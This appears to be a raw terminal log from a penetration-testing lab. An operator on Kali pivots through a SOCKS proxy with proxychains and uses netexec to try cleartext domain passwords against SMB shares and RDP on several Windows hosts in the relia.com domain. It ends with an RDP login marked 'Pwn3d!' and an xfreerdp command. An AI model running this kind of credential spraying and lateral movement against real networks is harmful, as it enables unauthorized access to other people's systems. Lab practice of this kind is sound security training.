└─$ proxychains4 netexec smb 172.16.238.7 -u jum -p 'Castello1!' --shares 
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
SMB         172.16.238.7    445    INTRANET         [*] Windows Server 2022 Build 20348 x64 (name:INTRANET) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
SMB         172.16.238.7    445    INTRANET         [-] relia.com\jum:Castello1! STATUS_LOGON_FAILURE 
                                                                                                              
┌──(ed㉿kali)-[~]
└─$ proxychains4 netexec smb 172.16.238.7 -u jim -p 'Castello1!' --shares 
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
SMB         172.16.238.7    445    INTRANET         [*] Windows Server 2022 Build 20348 x64 (name:INTRANET) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
SMB         172.16.238.7    445    INTRANET         [+] relia.com\jim:Castello1! 
SMB         172.16.238.7    445    INTRANET         [*] Enumerated shares
SMB         172.16.238.7    445    INTRANET         Share           Permissions     Remark
SMB         172.16.238.7    445    INTRANET         -----           -----------     ------
SMB         172.16.238.7    445    INTRANET         ADMIN$                          Remote Admin
SMB         172.16.238.7    445    INTRANET         C$                              Default share
SMB         172.16.238.7    445    INTRANET         IPC$            READ            Remote IPC
                                                                                                              
┌──(ed㉿kali)-[~]
└─$ proxychains4 netexec smb 172.16.238.6 -u jim -p 'Castello1!' --shares 
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:135  ...  OK
SMB         172.16.238.6    445    DC02             [*] Windows Server 2022 Build 20348 x64 (name:DC02) (domain:relia.com) (signing:True) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:445  ...  OK
SMB         172.16.238.6    445    DC02             [+] relia.com\jim:Castello1! 
SMB         172.16.238.6    445    DC02             [*] Enumerated shares
SMB         172.16.238.6    445    DC02             Share           Permissions     Remark
SMB         172.16.238.6    445    DC02             -----           -----------     ------
SMB         172.16.238.6    445    DC02             ADMIN$                          Remote Admin
SMB         172.16.238.6    445    DC02             C$                              Default share
SMB         172.16.238.6    445    DC02             IPC$            READ            Remote IPC
SMB         172.16.238.6    445    DC02             NETLOGON        READ            Logon server share 
SMB         172.16.238.6    445    DC02             SYSVOL          READ            Logon server share 
                                                                                                              
┌──(ed㉿kali)-[~]
└─$ for i in {19,21,15,30,14,20}; do proxychains4 netexec smb 172.16.238.${i} -u jim -p 'Castello1!' --shares
for> 
                                                                                                              
┌──(ed㉿kali)-[~]
└─$ for i in {19,21,15,30,14,20}; do proxychains4 netexec smb 172.16.238.${i} -u jim -p 'Castello1!' --shares; done
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.19:445 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.19:445 <--socket error or timeout!
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
SMB         172.16.238.21   445    FILES            [*] Windows Server 2022 Build 20348 x64 (name:FILES) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
SMB         172.16.238.21   445    FILES            [+] relia.com\jim:Castello1! 
SMB         172.16.238.21   445    FILES            [*] Enumerated shares
SMB         172.16.238.21   445    FILES            Share           Permissions     Remark
SMB         172.16.238.21   445    FILES            -----           -----------     ------
SMB         172.16.238.21   445    FILES            ADMIN$                          Remote Admin
SMB         172.16.238.21   445    FILES            apps            READ            
SMB         172.16.238.21   445    FILES            C$                              Default share
SMB         172.16.238.21   445    FILES            IPC$            READ            Remote IPC
SMB         172.16.238.21   445    FILES            monitoring                      
SMB         172.16.238.21   445    FILES            scripts                         
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
SMB         172.16.238.15   445    WK02             [*] Windows 11 Build 22000 x64 (name:WK02) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
SMB         172.16.238.15   445    WK02             [+] relia.com\jim:Castello1! 
SMB         172.16.238.15   445    WK02             [*] Enumerated shares
SMB         172.16.238.15   445    WK02             Share           Permissions     Remark
SMB         172.16.238.15   445    WK02             -----           -----------     ------
SMB         172.16.238.15   445    WK02             ADMIN$                          Remote Admin
SMB         172.16.238.15   445    WK02             C$                              Default share
SMB         172.16.238.15   445    WK02             IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
SMB         172.16.238.30   445    WEBBY            [*] Windows Server 2022 Build 20348 x64 (name:WEBBY) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
SMB         172.16.238.30   445    WEBBY            [+] relia.com\jim:Castello1! 
SMB         172.16.238.30   445    WEBBY            [*] Enumerated shares
SMB         172.16.238.30   445    WEBBY            Share           Permissions     Remark
SMB         172.16.238.30   445    WEBBY            -----           -----------     ------
SMB         172.16.238.30   445    WEBBY            ADMIN$                          Remote Admin
SMB         172.16.238.30   445    WEBBY            C$                              Default share
SMB         172.16.238.30   445    WEBBY            IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
SMB         172.16.238.14   445    WK01             [*] Windows 11 Build 22000 x64 (name:WK01) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
SMB         172.16.238.14   445    WK01             [+] relia.com\jim:Castello1! 
SMB         172.16.238.14   445    WK01             [*] Enumerated shares
SMB         172.16.238.14   445    WK01             Share           Permissions     Remark
SMB         172.16.238.14   445    WK01             -----           -----------     ------
SMB         172.16.238.14   445    WK01             ADMIN$                          Remote Admin
SMB         172.16.238.14   445    WK01             C$                              Default share
SMB         172.16.238.14   445    WK01             IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf

└─$ for i in {19,21,15,30,14,20}; do proxychains4 netexec smb 172.16.238.${i} -u maildmz -p 'DPuBT9tGCBrTbR' --shares; done
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.19:445 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.19:445 <--socket error or timeout!
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
SMB         172.16.238.21   445    FILES            [*] Windows Server 2022 Build 20348 x64 (name:FILES) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
SMB         172.16.238.21   445    FILES            [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.21   445    FILES            [*] Enumerated shares
SMB         172.16.238.21   445    FILES            Share           Permissions     Remark
SMB         172.16.238.21   445    FILES            -----           -----------     ------
SMB         172.16.238.21   445    FILES            ADMIN$                          Remote Admin
SMB         172.16.238.21   445    FILES            apps            READ            
SMB         172.16.238.21   445    FILES            C$                              Default share
SMB         172.16.238.21   445    FILES            IPC$            READ            Remote IPC
SMB         172.16.238.21   445    FILES            monitoring                      
SMB         172.16.238.21   445    FILES            scripts                         
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
SMB         172.16.238.15   445    WK02             [*] Windows 11 Build 22000 x64 (name:WK02) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
SMB         172.16.238.15   445    WK02             [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.15   445    WK02             [*] Enumerated shares
SMB         172.16.238.15   445    WK02             Share           Permissions     Remark
SMB         172.16.238.15   445    WK02             -----           -----------     ------
SMB         172.16.238.15   445    WK02             ADMIN$                          Remote Admin
SMB         172.16.238.15   445    WK02             C$                              Default share
SMB         172.16.238.15   445    WK02             IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
SMB         172.16.238.30   445    WEBBY            [*] Windows Server 2022 Build 20348 x64 (name:WEBBY) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
SMB         172.16.238.30   445    WEBBY            [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.30   445    WEBBY            [*] Enumerated shares
SMB         172.16.238.30   445    WEBBY            Share           Permissions     Remark
SMB         172.16.238.30   445    WEBBY            -----           -----------     ------
SMB         172.16.238.30   445    WEBBY            ADMIN$                          Remote Admin
SMB         172.16.238.30   445    WEBBY            C$                              Default share
SMB         172.16.238.30   445    WEBBY            IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
SMB         172.16.238.14   445    WK01             [*] Windows 11 Build 22000 x64 (name:WK01) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
SMB         172.16.238.14   445    WK01             [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.14   445    WK01             [*] Enumerated shares
SMB         172.16.238.14   445    WK01             Share           Permissions     Remark
SMB         172.16.238.14   445    WK01             -----           -----------     ------
SMB         172.16.238.14   445    WK01             ADMIN$                          Remote Admin
SMB         172.16.238.14   445    WK01             C$                              Default share
SMB         172.16.238.14   445    WK01             IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.20:445 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.20:445 <--socket error or timeout!
                                                                                                              
┌──(ed㉿kali)-[~]
└─$ for i in {6,7,19,21,15,30,14,20}; do proxychains4 netexec smb 172.16.238.${i} -u maildmz -p 'DPuBT9tGCBrTbR' --shares; done
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:135  ...  OK
SMB         172.16.238.6    445    DC02             [*] Windows Server 2022 Build 20348 x64 (name:DC02) (domain:relia.com) (signing:True) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.6:445  ...  OK
SMB         172.16.238.6    445    DC02             [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.6    445    DC02             [*] Enumerated shares
SMB         172.16.238.6    445    DC02             Share           Permissions     Remark
SMB         172.16.238.6    445    DC02             -----           -----------     ------
SMB         172.16.238.6    445    DC02             ADMIN$                          Remote Admin
SMB         172.16.238.6    445    DC02             C$                              Default share
SMB         172.16.238.6    445    DC02             IPC$            READ            Remote IPC
SMB         172.16.238.6    445    DC02             NETLOGON        READ            Logon server share 
SMB         172.16.238.6    445    DC02             SYSVOL          READ            Logon server share 
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:135  ...  OK
SMB         172.16.238.7    445    INTRANET         [*] Windows Server 2022 Build 20348 x64 (name:INTRANET) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.7:445  ...  OK
SMB         172.16.238.7    445    INTRANET         [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.7    445    INTRANET         [*] Enumerated shares
SMB         172.16.238.7    445    INTRANET         Share           Permissions     Remark
SMB         172.16.238.7    445    INTRANET         -----           -----------     ------
SMB         172.16.238.7    445    INTRANET         ADMIN$                          Remote Admin
SMB         172.16.238.7    445    INTRANET         C$                              Default share
SMB         172.16.238.7    445    INTRANET         IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.19:445 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.19:445 <--socket error or timeout!
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:135  ...  OK
SMB         172.16.238.21   445    FILES            [*] Windows Server 2022 Build 20348 x64 (name:FILES) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.21:445  ...  OK
SMB         172.16.238.21   445    FILES            [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.21   445    FILES            [*] Enumerated shares
SMB         172.16.238.21   445    FILES            Share           Permissions     Remark
SMB         172.16.238.21   445    FILES            -----           -----------     ------
SMB         172.16.238.21   445    FILES            ADMIN$                          Remote Admin
SMB         172.16.238.21   445    FILES            apps            READ            
SMB         172.16.238.21   445    FILES            C$                              Default share
SMB         172.16.238.21   445    FILES            IPC$            READ            Remote IPC
SMB         172.16.238.21   445    FILES            monitoring                      
SMB         172.16.238.21   445    FILES            scripts                         
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:135  ...  OK
SMB         172.16.238.15   445    WK02             [*] Windows 11 Build 22000 x64 (name:WK02) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.15:445  ...  OK
SMB         172.16.238.15   445    WK02             [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.15   445    WK02             [*] Enumerated shares
SMB         172.16.238.15   445    WK02             Share           Permissions     Remark
SMB         172.16.238.15   445    WK02             -----           -----------     ------
SMB         172.16.238.15   445    WK02             ADMIN$                          Remote Admin
SMB         172.16.238.15   445    WK02             C$                              Default share
SMB         172.16.238.15   445    WK02             IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:135  ...  OK
SMB         172.16.238.30   445    WEBBY            [*] Windows Server 2022 Build 20348 x64 (name:WEBBY) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.30:445  ...  OK
SMB         172.16.238.30   445    WEBBY            [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.30   445    WEBBY            [*] Enumerated shares
SMB         172.16.238.30   445    WEBBY            Share           Permissions     Remark
SMB         172.16.238.30   445    WEBBY            -----           -----------     ------
SMB         172.16.238.30   445    WEBBY            ADMIN$                          Remote Admin
SMB         172.16.238.30   445    WEBBY            C$                              Default share
SMB         172.16.238.30   445    WEBBY            IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:135  ...  OK
SMB         172.16.238.14   445    WK01             [*] Windows 11 Build 22000 x64 (name:WK01) (domain:relia.com) (signing:False) (SMBv1:None)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.238.14:445  ...  OK
SMB         172.16.238.14   445    WK01             [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         172.16.238.14   445    WK01             [*] Enumerated shares
SMB         172.16.238.14   445    WK01             Share           Permissions     Remark
SMB         172.16.238.14   445    WK01             -----           -----------     ------
SMB         172.16.238.14   445    WK01             ADMIN$                          Remote Admin
SMB         172.16.238.14   445    WK01             C$                              Default share
SMB         172.16.238.14   445    WK01             IPC$            READ            Remote IPC
[proxychains] config file found: /etc/proxychains4.conf



─$ proxychains4 netexec rdp 172.16.244.7 -u michelle -p 'NotMyPassword0k?'

[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[*] Initializing RDP protocol database
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.244.7:3389  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.244.7:3389  ...  OK
RDP         172.16.244.7    3389   INTRANET         [*] Windows 10 or Windows Server 2016 Build 20348 (name:INTRANET) (domain:relia.com) (nla:False)
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.244.7:3389  ...  OK
RDP         172.16.244.7    3389   INTRANET         [+] relia.com\michelle:NotMyPassword0k? (Pwn3d!)



]
└─$ proxychains4 xfreerdp /u:michelle /p:'NotMyPassword0k?' /d:relia.com /v:172.16.244.7
